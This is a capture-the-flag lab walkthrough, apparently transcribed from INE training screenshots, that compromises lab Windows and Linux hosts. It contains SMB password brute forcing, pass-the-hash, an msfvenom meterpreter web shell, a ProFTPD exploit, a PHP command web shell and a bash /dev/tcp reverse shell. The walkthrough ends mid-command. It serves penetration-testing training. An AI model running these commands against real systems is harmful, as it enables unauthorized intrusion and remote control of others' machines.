A target machine is accessible at target.ine.local. Identify the services and capure the flags.

- Flag 1: Looks like smb user tom has not changed his password from a very long time.
- Flag 2: Using the NTLM hash list discovered in the previous challenge, can you compromise the smb user nancy?
- Flag 3: I wonder what the hint found in the previous challenge be useful for!
- Flag 4: Can you compromise the target machine and retrieve the C://flag4.txt file?

The following wordlist will be useful:

- `/usr/share/wordlists/metasploit/unix_passwords.txt`

Tools

- Metasploit
- Nmap
- smbmap
- Firefox

ACTIVITY STATUS: UNSTARTED

0 of 4 flags captured

| Task | Answer |
| --- | --- |
| Looks like smb user tom has not changed his password from a very long time. | |
| Using the NTLM hash list discovered in the previous challenge, can you compromise the smb user nancy? | |
| I wonder what the hint found in the previous challenge be useful for! | |
| Can you compromise the target machine and retrieve the C://flag4.txt file? | |

Not Running

Skill Check — For the best experience, choose the region closest to you. Then, start the lab to begin.

- Asia-India — We selected the closest region for you. You can change it if needed.
- Keyboard layout: English (US)

Start lab

Please start the lab to submit flags.

## PAGE 32

**[1]**

```text
root@INE:~# nmap -sS -A -p- -Pn target.ine.local
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-24 22:13 IST
Nmap scan report for target.ine.local (10.5.31.125)
Host is up (0.0025s latency).
Not shown: 65523 closed tcp ports (reset)
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
| ftp-syst:
|_  SYST: Windows_NT
80/tcp    open  http          Microsoft IIS httpd 8.5
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: IIS Windows Server
|_http-server-header: Microsoft-IIS/8.5
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3389/tcp  open  ssl/ms-wbt-server?
|_ssl-date: 2026-11-24T16:45:24+00:00; -1s from scanner time.
| rdp-ntlm-info:
|   Target_Name: WIN-M878Q9NE9S6
|   NetBIOS_Domain_Name: WIN-M878Q9NE9S6
|   NetBIOS_Computer_Name: WIN-M878Q9NE9S6
|   DNS_Domain_Name: WIN-M878Q9NE9S6
|   DNS_Computer_Name: WIN-M878Q9NE9S6
|   Product_Version: 6.3.9600
|_  System_Time: 2026-11-24T16:45:16+00:00
| ssl-cert: Subject: commonName=WIN-M878Q9NE9S6
| Not valid before: 2026-08-19T10:18:20
|_Not valid after:  2027-02-18T10:18:20
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49171/tcp open  msrpc         Microsoft Windows RPC
49183/tcp open  msrpc         Microsoft Windows RPC
```

**[2]**

```text
Network Distance: 3 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-11-24T16:45:18
|_  start_date: 2026-11-24T16:37:47
| smb2-security-mode:
|   3.0.2:
|_    Message signing enabled but not required
|_clock-skew: mean: -1s, deviation: 0s, median: -1s

TRACEROUTE (using port 143/tcp)
HOP RTT      ADDRESS
1   0.04 ms  ap-south-16 (10.10.36.1)
2   ...
3   3.08 ms  target.ine.local (10.5.31.125)
```

## PAGE 33

**[1]**

```text
[+] 10.5.31.125:445 - 10.5.31.125:445 - Success: '.\tom:felipe'
[*] target.ine.local:445 - Scanned 1 of 1 hosts (100% complete)
[*] target.ine.local:445 - Bruteforce completed, 1 credential was successful.
[*] target.ine.local:445 - You can open an SMB session with these credentials and CreateSession set to true
[*] Auxiliary module execution completed
msf6 auxiliary(scanner/smb/smb_login) >
```

**[2]**

```text
SMBMap - Samba Share Enumerator v1.10.2 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB
[*] Established 1 SMB connections(s) and 1 authentidated session(s)

[+] IP: 10.5.31.125:445  Name: target.ine.local                    Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share
        D$                                                      NO ACCESS       Default share
        HRDocuments                                             READ ONLY
        IPC$                                                    READ ONLY       Remote IPC
        ITResources                                             NO ACCESS
        print$                                                  READ ONLY       Printer Drivers
```

**[3]**

```text
root@INE:~# smbclient //target.ine.local/HRDocuments -U tom
Password for [WORKGROUP\tom]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Tue Nov 24 22:09:03 2026
  ..                                  D        0  Tue Nov 24 22:09:03 2026
  flag1.txt                           A       34  Tue Nov 24 22:09:03 2026
  leaked-hashes.txt                   A     6665  Fri Jun 14 11:35:55 2024

                5678591 blocks of size 4096. 61781 blocks available
smb: \> get flag1.txt
getting file \flag1.txt of size 34 as flag1.txt (2.1 KiloBytes/sec) (average 2.1 KiloBytes/sec)
smb: \> get leaked-hashes.txt
getting file \leaked-hashes.txt of size 6665 as leaked-hashes.txt (95.7 KiloBytes/sec) (average 77.9 KiloBytes/sec)
smb: \>
```

**[4]**

```text
root@INE:~# cat flag1.txt
8d10d13336c64701b0ff7e92a66bc6fd

root@INE:~# cat leaked-hashes.txt
aad3b435b51404eeaad3b435b51404ee:a3dwea4b4v957f2e037rf75cfe5218ed
aad3b435b51404eeaad3b435b51404ee:33f0bc3a5ea6ea0a0eb8d81e8a3c18e0
aad3b435b51404eeaad3b435b51404ee:2b6fb4dca01db3065f8ef2a654aeaf14
aad3b435b51404eeaad3b435b51404ee:8f06e3a0fda656e3f7c5b35b7e332e98
```

The first NT hash is reproduced exactly as displayed; it contains characters outside the hex range.

**[5]**

```text
Desktop  Documents  Downloads  flag1.txt  leaked-hashes.txt  Music  Pictures  Public  Templates  thinclient_drives  Videos

msf6 auxiliary(scanner/smb/smb_login) > set pass_file leaked-hashes.txt
pass_file => leaked-hashes.txt
msf6 auxiliary(scanner/smb/smb_login) > unset SMBUser
Unsetting SMBUser...
[!] Variable "SMBUser" unset - but will use a default value still. If this is not desired, set it to a new value or attempt to clear it with set --clear SMBUser
msf6 auxiliary(scanner/smb/smb_login) > set smbuser nancy
smbuser => nancy
msf6 auxiliary(scanner/smb/smb_login) > unset SMBPass
Unsetting SMBPass...
[!] Variable "SMBPass" unset - but will continue to use the globally set value as a preference. If this is not desired, either run set --clear SMBPass or unsetg SMBPass
msf6 auxiliary(scanner/smb/smb_login) > run
```

[screenshot ends here]

## PAGE 34

**[1]**

```text
[+] 10.5.31.125:445 - 10.5.31.125:445 - Success: '.\nancy:aad3b435b51404eeaad3b435b51404ee:b3ddea4b4b957f3e037af75cfe5317ad'
[*] target.ine.local:445 - Scanned 1 of 1 hosts (100% complete)
[*] target.ine.local:445 - Bruteforce completed, 1 credential was successful.
[*] target.ine.local:445 - You can open an SMB session with these credentials and CreateSession set to true
[*] Auxiliary module execution completed
```

**[2]**

```text
root@INE:~# smbclient //10.5.31.125/ITResources -U nancy --pw-nt-hash b3ddea4b4b957f3e037af75cfe5317ad
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Tue Nov 24 22:09:03 2026
  ..                                  D        0  Tue Nov 24 22:09:03 2026
  flag2.txt                           A       34  Tue Nov 24 22:09:03 2026
  hint.txt                            A       71  Thu Jun 13 16:00:47 2024

                5678591 blocks of size 4096. 61713 blocks available
smb: \> get flag2.txt
getting file \flag2.txt of size 34 as flag2.txt (4.7 KiloBytes/sec) (average 4.7 KiloBytes/sec)
smb: \> get hint.txt
getting file \hint.txt of size 71 as hint.txt (8.7 KiloBytes/sec) (average 6.8 KiloBytes/sec)
smb: \> exit

root@INE:~# cat flag2.txt
5e41a53db11a46ce9b42e33a893848e1

root@INE:~# cat hint.txt
Who knows, these creds might come handy! ——> david:omnitrix_9901
```

## PAGE 35

**[1]**

```text
root@INE:~# ftp target.ine.local
Connected to target.ine.local.
220 Microsoft FTP Service
Name (target.ine.local:root): david
331 Password required
Password:
230 User logged in.
Remote system type is Windows_NT.
ftp> ls
229 Entering Extended Passive Mode (|||49246|)
150 Opening ASCII mode data connection.
06-13-24  10:36AM       <DIR>          aspnet_client
11-24-26  05:34PM                   34 flag3.txt
06-13-24  10:34AM                99710 iis-85.png
06-13-24  10:34AM                  701 iisstart.htm
226 Transfer complete.
ftp> get flag3.txt
local: flag3.txt remote: flag3.txt
229 Entering Extended Passive Mode (|||49249|)
125 Data connection already open; Transfer starting.
100% [======================================]
226 Transfer complete.
34 bytes received in 00:00 (16.77 KiB/s)
ftp> get iisstart.htm
local: iisstart.htm remote: iisstart.htm
229 Entering Extended Passive Mode (|||49251|)
150 Opening ASCII mode data connection.
100% [======================================]
226 Transfer complete.
701 bytes received in 00:00 (23.63 KiB/s)
ftp> get aspnet_client
local: aspnet_client remote: aspnet_client
229 Entering Extended Passive Mode (|||49252|)
550 Access is denied.
ftp>
```

## PAGE 36

**[1]**

```text
root@INE:~# msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.36.3 LPORT=4444 -f aspx -o /root/shell.aspx
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 510 bytes
Final size of aspx file: 3665 bytes
Saved as: /root/shell.aspx

root@INE:~# head -5 /root/shell.aspx
# should show <%@ Page Language="C#" ...
file /root/shell.aspx
<%@ Page Language="C#" AutoEventWireup="true" %>
<%@ Import Namespace="System.IO" %>
<script runat="server">
private static Int32 MEM_COMMIT=0x1000;
private static IntPtr PAGE_EXECUTE_READWRITE=(IntPtr)0x40;
/root/shell.aspx: HTML document, ASCII text
```

**[2]**

```text
root@INE:~# ftp target.ine.local
Connected to target.ine.local.
220 Microsoft FTP Service
Name (target.ine.local:root): david
331 Password required
Password:
230 User logged in.
Remote system type is Windows_NT.
ftp> put /root/shell.aspx
local: /root/shell.aspx remote: /root/shell.aspx
229 Entering Extended Passive Mode (|||49346|)
550 The system cannot find the path specified.
ftp> binary
200 Type set to I.
ftp> put /root/shell.aspx shell.aspx
local: /root/shell.aspx remote: shell.aspx
229 Entering Extended Passive Mode (|||49349|)
125 Data connection already open; Transfer starting.
100% [======================================]
226 Transfer complete.
3665 bytes sent in 00:00 (1.82 MiB/s)
ftp> ls
229 Entering Extended Passive Mode (|||49357|)
125 Data connection already open; Transfer starting.
06-13-24  10:36AM       <DIR>          aspnet_client
11-24-26  05:34PM                   34 flag3.txt
06-13-24  10:34AM                99710 iis-85.png
06-13-24  10:34AM                  701 iisstart.htm
11-24-26  05:54PM                 3665 shell.aspx
226 Transfer complete.
ftp>
```

## PAGE 37

**[1]**

```text
msf6 exploit(multi/handler) > set Lhost 10.10.36.3
lhost => 10.10.36.3
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > run

[*] Started reverse TCP handler on 10.10.36.3:4444
[*] Sending stage (201798 bytes) to 10.5.19.13
[*] Meterpreter session 1 opened (10.10.36.3:4444 -> 10.5.19.13:49361) at 2026-11-24 23:25:20 +0530

meterpreter >
```

**[2]**

```text
meterpreter > getsystem
... got system via technique 5 (Named Pipe Impersonation (PrintSpooler variant)).

meterpreter >
```

**[3]**

```text
meterpreter > pwd && cat flag4.txt
c:\

meterpreter > cat flag4.txt
6c716a65f3414181a6a35a380c3dd7c5
meterpreter >
```

**[4]**

Scenario & Scope

- You have just begun your first job as a Junior Penetration Tester and have been assigned to assist in performing a penetration test on a client's network.
- The pentest lead was pleased with your ability to gain access to the Windows Server target and has assigned you to perform a pentest on a Linux server on the client's network.
- Your primary objectives are:
  - Identify services running on the target
  - Identify vulnerabilities within the services
  - Exploit these vulnerabilities to obtain an initial foothold

Note: You are permitted to use the Metasploit Framework

## PAGE 38

**[1]**

```text
Stats: 0:01:20 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 95.45% done; ETC: 02:50 (0:00:04 remaining)
Stats: 0:02:08 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 95.45% done; ETC: 02:51 (0:00:06 remaining)
Nmap scan report for demo.ine.local (10.2.20.22)
Host is up (0.0032s latency).
Not shown: 9978 closed tcp ports (reset)
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
23/tcp   open  telnet      Linux telnetd
25/tcp   open  smtp        Postfix smtpd
51/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp  open  rpcbind     2 (RPC #100000)
139/tcp  open  netbios-ssn (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
512/tcp  open  exec?
513/tcp  open  login?
514/tcp  open  tcpwrapped
1099/tcp open  java-rmi    GNU Classpath grmiregistry
1524/tcp open  ingreslock?
3306/tcp open  mysql       MySQL 5.0.51a-3ubuntu5
3632/tcp open  distccd     distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))
5432/tcp open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
6667/tcp open  irc         Unreal IRCd
6697/tcp open  irc         UnrealIRCd
8009/tcp open  ajp13       Apache Jserv (Protocol v1.3)
8180/tcp open  http        Apache Tomcat/Coyote JSP engine 1.1
8787/tcp open  drb         Ruby DRb RMI (Ruby 1.8; path /usr/lib/ruby/1.8/drb)
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port1524-TCP:V=7.92%I=7%D=1/25%Time=61EF17D7%P=x86_64-pc-linux-gnu%r(NU
```

[screenshot ends here]

**[2]**

```text
msf6 auxiliary(scanner/smtp/smtp_enum) > run

[*] 10.2.17.5:25 - 10.2.17.5:25 Banner: 220 metasploitable.localdomain ESMTP Postfix (Ubuntu)
[+] 10.2.17.5:25 - 10.2.17.5:25 Users found: , backup, bin, daemon, distccd, ftp, games, gnats, irc, libuuid, list, lp, mail, man, mysql, news, nobody, postfix, postgres, postmaster, proxy, service, sshd, sync, sys, syslog, user, uucp, www-data
[*] 10.2.17.5:25 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

**[3]**

```text
root@attackdefense:~# hydra -l service -P /usr/share/metasploit-framework/data/wordlists/unix_users.txt 10.2.17.5 ftp
Hydra v9.2 (c) 2021 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2022-01-25 03:56:48
[DATA] max 16 tasks per 1 server, overall 16 tasks, 168 login tries (l:1/p:168), ~11 tries per task
[DATA] attacking ftp://10.2.17.5:21/
[21][ftp] host: 10.2.17.5   login: service   password: service
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2022-01-25 03:57:12
root@attackdefense:~#
```

## PAGE 39

**[1]**

```text
ftp> put shell.php
local: shell.php remote: shell.php
200 EPRT command successful. Consider using EPSV.
553 Could not create file.
ftp> cd dav
250 Directory successfully changed.
ftp> put shell.php
local: shell.php remote: shell.php
200 EPRT command successful. Consider using EPSV.
150 Ok to send data.
100% [======================================]    5402    30.45 MiB/s    00:00 ETA
226 Transfer complete.
```

**[2]**

```text
ftp> cd /var/www
250 Directory successfully changed.
ftp> ls
200 EPRT command successful. Consider using EPSV.
150 Here comes the directory listing.
drwxrwxrwt   2  0    0     4096 May 20  2012 dav
drwxr-xr-x   8 33   33    4096 May 20  2012 dvwa
-rw-r--r--   1 33   33     891 May 20  2012 index.php
drwxr-xr-x  10 33   33    4096 May 14  2012 mutillidae
drwxr-xr-x  11 33   33    4096 May 14  2012 phpMyAdmin
-rw-r--r--   1 33   33      19 Apr 16  2010 phpinfo.php
drwxr-xr-x   3 33   33    4096 May 14  2012 test
drwxrwxr-x  22 33   33   20480 Apr 19  2010 tikiwiki
drwxrwxr-x  22 33   33   20480 Apr 16  2010 tikiwiki-old
drwxr-xr-x   7 33   33    4096 Apr 16  2010 twiki
226 Directory send OK.
```

`phpinfo.php` and `tikiwiki-old` wrap onto a second line in the capture.

## PAGE 40

**[1]**

Host & Network Penetration Testing: Exploitation CTF 3

Lab Environment

Two machines are accessible at target1.ine.local and target2.ine.local. Enumerate the targets, identify and exploit the misconfigurations or vulnerabilities to capture the flags. The flag is in an md5 hash format.

- Flag 1: A vulnerable service maybe running on target1.ine.local. If exploitable, retrieve the flag from the root directory.
- Flag 2: Further, a quick interaction with a local network service on target1.ine.local may reveal this flag. Use the hint given in the previous flag.
- Flag 3: A misconfigured service running on target2.ine.local may help you gain access to the machine. Can you retrieve the flag from the root directory?
- Flag 4: Can you escalate to root on target2.ine.local and read the flag from the restricted /root directory?

Tools

- Metasploit
- Nmap
- Python3
- Netcat
- smbmap
- smbclient
- Netstat

ACTIVITY STATUS: UNSTARTED

0 of 4 flags captured

| Task | Answer |
| --- | --- |
| A vulnerable service maybe running on target1.ine.local. If exploitable, retrieve the flag from the root directory. | |
| Further, a quick interaction with a local network service on target1.ine.local may reveal this flag. Use the hint given in the previous flag. | |
| A misconfigured service running on target2.ine.local may help you gain access to the machine. Can you retrieve the flag from the root directory? | |
| Can you escalate to root on target2.ine.local and read the flag from the restricted /root directory? | |

**[2]**

```text
msf6 exploit(unix/ftp/proftpd_modcopy_exec) > sessions

Active sessions
===============

 Id  Name  Type      Information                            Connection
 --  ----  ----      -----------                            ----------
 1         shell cmd/unix                                     192.153.25.2:4444 -> 192.153.25.3:35500 (192.153.25.3)

msf6 exploit(unix/ftp/proftpd_modcopy_exec) > session -u 1
[-] Unknown command: session. Did you mean sessions? Run the help command for more details.
msf6 exploit(unix/ftp/proftpd_modcopy_exec) > sessions -u 1
[*] Executing 'post/multi/manage/shell_to_meterpreter' on session(s): [1]
[*] Upgrading session ID: 1
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 192.153.25.2:4433
[*] Sending stage (1017704 bytes) to 192.153.25.3
[*] Meterpreter session 2 opened (192.153.25.2:4433 -> 192.153.25.3:51996) at 2026-11-25 14:17:45 +0530
[*] Command stager progress: 100.00% (773/773 bytes)
msf6 exploit(unix/ftp/proftpd_modcopy_exec) > sessions

Active sessions
===============

 Id  Name         Type                     Information                             Connection
 --  ----         ----                     -----------                             ----------
 1                shell cmd/unix                                                    192.153.25.2:4444 -> 192.153.25.3:35500 (192.153.25.3)
 2                meterpreter x86/linux    www-data @ target1.ine.local            192.153.25.2:4433 -> 192.153.25.3:51996 (192.153.25.3)

msf6 exploit(unix/ftp/proftpd_modcopy_exec) > session 2
[-] Unknown command: session. Did you mean sessions? Run the help command for more details.
msf6 exploit(unix/ftp/proftpd_modcopy_exec) > sessions 2
[*] Starting interaction with 2...

meterpreter >
```

## PAGE 41

**[1]**

```text
msf6 exploit(unix/ftp/proftpd_modcopy_exec) > show options

Module options (exploit/unix/ftp/proftpd_modcopy_exec):

   Name       Current Setting   Required  Description
   ----       ---------------   --------  -----------
   CHOST                        no        The local client address
   CPORT                        no        The local client port
   Proxies                      no        A proxy chain of format type:host:port[,type:host:port][...]
   RHOSTS     target1.ine.local yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
   RPORT      80                yes       HTTP port (TCP)
   RPORT_FTP  21                yes       FTP port
   SITEPATH   /var/www/html     yes       Absolute writable website path
   SSL        false             no        Negotiate SSL/TLS for outgoing connections
   TARGETURI  /                 yes       Base path to the website
   TMPPATH    /tmp              yes       Absolute writable path
   VHOST                        no        HTTP server virtual host

Payload options (cmd/unix/reverse_netcat):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST  192.153.25.2     yes       The listen address (an interface may be specified)
   LPORT  4444             yes       The listen port

Exploit target:

   Id  Name
   --  ----
   0   ProFTPD 1.3.5

View the full module info with the info, or info -d command.
```

**[2]**

```text
meterpreter > cat /flag1.txt
FLAG1{317e595b9c104366932471d668b2f466}
Remember, the magical word is 'letmein'

meterpreter >
```

## PAGE 42

**[1]**

```text
meterpreter > cat /flag1.txt
FLAG1{317e595b9c104366932471d668b2f466}
Remember, the magical word is 'letmein'
meterpreter > cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
meterpreter >
```

The first two commands repeat page 41's capture; this frame adds the `/etc/passwd` dump.

## PAGE 43

**[1]**

```text
meterpreter > shell
Process 26140 created.
Channel 3 created.
/bin/bash -i
bash: cannot set terminal process group (40): Inappropriate ioctl for device
bash: no job control in this shell
www-data@target1:~/html$ netstat
netstat
Active Internet connections (w/o servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State
tcp        1      0 target1.ine.local:http  INE:34997               CLOSE_WAIT
tcp        0      0 target1.ine.local:35500 INE:4444                ESTABLISHED
tcp        0      0 target1.ine.local:51996 INE:4433                ESTABLISHED
Active UNIX domain sockets (w/o servers)
Proto RefCnt Flags       Type       State         I-Node   Path
www-data@target1:~/html$ netstat -rn
netstat -rn
Kernel IP routing table
Destination     Gateway         Genmask         Flags   MSS Window  irtt Iface
192.153.25.0    0.0.0.0         255.255.255.0   U         0 0          0 eth0
www-data@target1:~/html$ netstat -tulp
netstat -tulp
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.11:40831        0.0.0.0:*               LISTEN
tcp        0      0 localhost:8888          0.0.0.0:*               LISTEN
tcp        0      0 0.0.0.0:http            0.0.0.0:*               LISTEN
tcp        0      0 0.0.0.0:ftp             0.0.0.0:*               LISTEN
udp        0      0 127.0.0.11:42771        0.0.0.0:*
www-data@target1:~/html$ nc
nc
usage: nc [-46CDdFhklNnrStUuvZz] [-I length] [-i interval] [-M ttl]
          [-m minttl] [-O length] [-P proxy_username] [-p source_port]
          [-q seconds] [-s source] [-T keyword] [-V rtable] [-W recvlimit] [-w timeout]
          [-X proxy_protocol] [-x proxy_address[:port]] [destination] [port]
www-data@target1:~/html$ nc localhost 8888
nc localhost 8888
Enter the secret passphrase: Letmein
FLAG2{a4e2fae2d49b4586bb31cdfb3b7b91d6}
```

The `netstat` tables are rendered in wide, spaced columns in the capture; the rows above are re-joined to their correct columns.

**[2]**

```text
www-data@target1:~/html$ netstat -a
netstat -a
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State
tcp        0      0 127.0.0.11:40831        0.0.0.0:*               LISTEN
tcp        0      0 localhost:8888          0.0.0.0:*               LISTEN
tcp        0      0 0.0.0.0:http            0.0.0.0:*               LISTEN
tcp        0      0 0.0.0.0:ftp             0.0.0.0:*               LISTEN
tcp        1      0 target1.ine.local:http  INE:34997               CLOSE_WAIT
tcp        0      0 target1.ine.local:35500 INE:4444                ESTABLISHED
tcp        0      0 target1.ine.local:51996 INE:4433                ESTABLISHED
udp        0      0 127.0.0.11:42771        0.0.0.0:*
Active UNIX domain sockets (servers and established)
Proto RefCnt Flags       Type       State         I-Node   Path
unix  2      [ acc ]     STREAM     LISTENING     203953220 /var/run/supervisor.sock.57
www-data@target1:~/html$
```

## PAGE 44

**[1]**

```text
root@INE:~# nmap -Pn -A -sS -p- target2.ine.local
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-25 14:08 IST
Nmap scan report for target2.ine.local (192.153.25.4)
Host is up (0.000052s latency).
Not shown: 65532 closed tcp ports (reset)
PORT    STATE SERVICE     VERSION
80/tcp  open  http        Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Can you Pwn me?
139/tcp open  netbios-ssn Samba smbd 4.6.2
445/tcp open  netbios-ssn Samba smbd 4.6.2
MAC Address: 02:42:C0:99:19:04 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop

Host script results:
| smb2-time:
|   date: 2026-11-25T08:38:35
|_  start_date: N/A
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
|_nbstat: NetBIOS name: TARGET2, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)

TRACEROUTE
HOP RTT      ADDRESS
1   0.05 ms  target2.ine.local (192.153.25.4)
```

**[2]**

```text
192.153.25.4:139 - Login Failed: Unable to negotiate SMB1 with the remote host: Expecting SMB1 protocol with command=114, got SMB1 protocol with command=114, Status: (0x00000000) STATUS_SUCCESS: The operation completed successfully.
[!] 192.153.25.4:445 - peer_native_os is only available with SMB1 (current version: SMB3)
[!] 192.153.25.4:445 - peer_native_lm is only available with SMB1 (current version: SMB3)
[+] 192.153.25.4:445 - print$ - (DISK) Printer Drivers
[+] 192.153.25.4:445 - site-uploads - (DISK)
[+] 192.153.25.4:445 - IPC$ - (IPC|SPECIAL) IPC Service (target2 server (Samba, Ubuntu))
[*] target2.ine.local: - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
msf6 auxiliary(scanner/smb/smb_enumusers) > search smb enum user

Matching Modules
================

   #  Name                                                      Disclosure Date  Rank    Check  Description
   -  ----                                                      ---------------  ----    -----  -----------
   0  auxiliary/admin/mssql/mssql_enum_domain_accounts_sqli                      normal  No     Microsoft SQL Server SQLi SUSER_SNAME Windows Domain Account Enumeration
   1  auxiliary/admin/mssql/mssql_enum_domain_accounts                           normal  No     Microsoft SQL Server SUSER_SNAME Windows Domain Account Enumeration
   2  auxiliary/scanner/smb/psexec_loggedin_users                                normal  No     Microsoft Windows Authenticated Logged In Users Enumeration
   3  auxiliary/scanner/smb/smb_enumusers_domain                                 normal  No     Domain User Enumeration
   4  auxiliary/scanner/smb/smb_enum_gpp                                   0       normal  No     Group Policy Preference Saved Passwords Enumeration
   5  auxiliary/scanner/smb/smb_lookupsid                                   c       normal  No     SID User Enumeration (LookupSid)
   6     \_ action: DOMAIN                                                   .       .              Enumerate domain accounts
   7     \_ action: LOCAL                                                    .       .              Enumerate local accounts
   8  auxiliary/scanner/smb/smb_enumusers                                   c       normal  No     User Enumeration (SAM EnumUsers)
   9  post/windows/gather/credentials/gpp                                   .       normal  No     Windows Gather Group Policy Preference Saved Passwords

Interact with a module by name or index. For example info 9, use 9 or use post/windows/gather/credentials/gpp

msf6 auxiliary(scanner/smb/smb_enumusers) > use 8
[*] New in Metasploit 6.4 - This module can target a SESSION or an RHOST
msf6 auxiliary(scanner/smb/smb_enumusers) > run
```

[screenshot ends here]

## PAGE 45

**[1]**

```text
root@INE:~# smbclient //target2.ine.local/site-uploads -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Tue Nov 19 13:25:31 2024
  ..                                  D        0  Tue Nov 19 13:25:31 2024

                1981311780 blocks of size 1024. 277012808 blocks available
smb: \>
```

**[2]**

```text
root@INE:~# cat > /tmp/shell.php <<'EOF'
<?php system($_GET['c']); ?>
EOF
root@INE:~# smbclient //target2.ine.local/site-uploads -N
Try "help" to get a list of possible commands.
smb: \> put /tmp/shell.php shell.php
putting file /tmp/shell.php as \shell.php (9.4 kb/s) (average 9.4 kb/s)
smb: \> exit
```

**[3]**

```text
root@INE:~# for p in \
site-uploads uploads upload files file \
site-uploads/uploads site/uploads \
site/uploads site/upload site/upload/uploads ; do
code=$(curl -s -o /dev/null -w "%{http_code}" "http://target2.ine.local/$p/shell.php")
echo "$code /$p/shell.php"
done
200 /site-uploads/shell.php
```

**[4]**

```text
root@INE:~# curl -G "http://target2.ine.local/site-uploads/shell.php" \
--data-urlencode "c=bash -c 'bash -i >& /dev/tcp/192.153.25.2/4446 0>&1'"
```

## PAGE 46

**[1]**

```text
root@INE:~# nc -lvnp 4446
listening on [any] 4446 ...
connect to [192.153.25.2] from (UNKNOWN) [192.153.25.4] 55282
bash: cannot set terminal process group (38): Inappropriate ioctl for device
bash: no job control in this shell
www-data@target2:/var/www/html/site-uploads$ ls /
ls /
bin
boot
dev
etc
flag3.txt
home
lib
lib32
lib64
libx32
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
www-data@target2:/var/www/html/site-uploads$ cat /flag3.txt
cat /flag3.txt
FLAG3{4313af9b25004a7a9ed0e4e801a49e49}
www-data@target2:/var/www/html/site-uploads$
```

**[2]**

```text
root@INE:~# msfvenom -p linux/x64/meterpreter/reverse_tcp \
